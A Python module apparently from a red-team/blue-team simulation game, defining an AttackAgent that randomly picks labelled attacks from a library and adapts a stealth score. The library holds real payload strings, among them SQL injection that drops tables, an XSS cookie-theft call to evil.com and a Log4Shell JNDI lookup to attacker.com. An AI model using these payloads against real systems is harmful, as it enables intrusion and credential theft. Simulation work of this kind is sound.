"""
AttackAgent — Red Team
Generates simulated cyber attacks with type, severity, payload, and stealth rating.
"""

import random
import uuid
from datetime import datetime, timezone
from dataclasses import dataclass, field
from typing import Optional


ATTACK_LIBRARY = [
    {
        "type": "SQL_INJECTION",
        "payloads": [
            "' OR '1'='1'; DROP TABLE users;--",
            "1 UNION SELECT username, password FROM users--",
            "'; INSERT INTO admin VALUES('hacker','pwned');--",
        ],
        "severity": "HIGH",
        "stealth": 0.55,
        "description": "Injects malicious SQL into database queries",
        "icon": "💉",
    },
    {
        "type": "DDOS",
        "payloads": [
            "SYN Flood: 50,000 req/sec from botnet cluster #4",
            "HTTP Flood: 120,000 GET /login requests/sec",
            "UDP Amplification: 300Gbps volumetric attack",
        ],
        "severity": "CRITICAL",
        "stealth": 0.05,
        "description": "Distributed denial of service flood attack",
        "icon": "🌊",
    },
    {
        "type": "PHISHING",
        "payloads": [
            "Spear-phish email targeting CFO with fake invoice PDF",
            "Clone of internal HR portal at https://hr-portal-secure.evil",
            "Credential harvest via fake VPN login page",
        ],
        "severity": "MEDIUM",
        "stealth": 0.80,
        "description": "Social engineering via deceptive communications",
        "icon": "🎣",
    },
    {
        "type": "XSS",
        "payloads": [
            "<script>fetch('https://evil.com/steal?c='+document.cookie)</script>",
            "<img src=x onerror=eval(atob('ZmV0Y2goJ...'))",
            "javascript:void(document.body.innerHTML='<h1>Hacked</h1>')",
        ],
        "severity": "MEDIUM",
        "stealth": 0.65,
        "description": "Cross-site scripting injects client-side malicious code",
        "icon": "🕷️",
    },
    {
        "type": "RCE",
        "payloads": [
            "CVE-2024-1234: Remote code exec via deserialization in API endpoint",
            "Log4Shell payload: ${jndi:ldap://attacker.com/exploit}",
            "Shell upload via unrestricted file upload endpoint",
        ],
        "severity": "CRITICAL",
        "stealth": 0.70,
        "description": "Remote code execution on target server",
        "icon": "💻",
    },
    {
        "type": "BRUTE_FORCE",
        "payloads": [
            "Password spray: admin/admin123 across 5000 accounts",
            "Credential stuffing: 1.2M leaked pairs from DarkWeb dump",
            "SSH brute force on port 22: rockyou.txt wordlist",
        ],
        "severity": "MEDIUM",
        "stealth": 0.35,
        "description": "Systematic credential guessing attack",
        "icon": "🔨",
    },
    {
        "type": "MITM",
        "payloads": [
            "ARP Poisoning to intercept LAN traffic between client and gateway",
            "SSL stripping on internal proxy node",
            "DNS hijack redirecting internal.corp.com to 10.0.0.66",
        ],
        "severity": "HIGH",
        "stealth": 0.75,
        "description": "Man-in-the-middle intercepts network communication",
        "icon": "🕵️",
    },
    {
        "type": "ZERO_DAY",
        "payloads": [
            "0-day in kernel driver (CVSS 9.8 - unpatched, no public knowledge)",
            "Supply chain compromise via malicious NPM package update",
            "Firmware exploit in edge router bypassing all defenses",
        ],
        "severity": "CRITICAL",
        "stealth": 0.92,
        "description": "Exploit for unknown, unpatched vulnerability",
        "icon": "☢️",
    },
]

SEVERITY_WEIGHTS = {
    "LOW": 1,
    "MEDIUM": 3,
    "HIGH": 5,
    "CRITICAL": 8,
}


@dataclass
class AttackEvent:
    attack_id: str
    round_number: int
    attack_type: str
    severity: str
    stealth: float           # 0.0 (obvious) → 1.0 (perfectly stealthy)
    payload: str
    description: str
    icon: str
    breach_value: int        # Points attacker gains on successful breach
    timestamp: str = field(default_factory=lambda: datetime.now(timezone.utc).isoformat())


class AttackAgent:
    """
    Red Team Agent — Selects and launches cyber attacks each round.
    Maintains an attack history and adapts stealth on repeated detection.
    """

    def __init__(self, seed: Optional[int] = None):
        self.rng = random.Random(seed)
        self.name = "AttackAgent"
        self.team = "RED"
        self.attack_history: list[AttackEvent] = []
        self._stealth_bonus = 0.0   # Increases each round a previous attack was caught early
        self._rounds_since_caught = 0

    def generate_attack(self, round_number: int) -> AttackEvent:
        """Pick an attack from the library and craft an AttackEvent."""
        template = self.rng.choice(ATTACK_LIBRARY)
        payload = self.rng.choice(template["payloads"])

        # Adaptive stealth: red team learns from being caught
        raw_stealth = template["stealth"] + self._stealth_bonus
        final_stealth = min(raw_stealth, 0.97)

        event = AttackEvent(
            attack_id=str(uuid.uuid4())[:8].upper(),
            round_number=round_number,
            attack_type=template["type"],
            severity=template["severity"],
            stealth=round(final_stealth, 3),
            payload=payload,
            description=template["description"],
            icon=template["icon"],
            breach_value=SEVERITY_WEIGHTS[template["severity"]],
        )
        self.attack_history.append(event)
        return event

    def notify_detected(self):
        """Called by referee when attack was caught — red team adapts."""
        self._stealth_bonus = min(self._stealth_bonus + 0.03, 0.20)
        self._rounds_since_caught = 0

    def notify_evaded(self):
        """Called by referee when attack evaded detection."""
        self._rounds_since_caught += 1

    @property
    def stats(self) -> dict:
        return {
            "total_attacks": len(self.attack_history),
            "stealth_bonus": round(self._stealth_bonus, 3),
        }
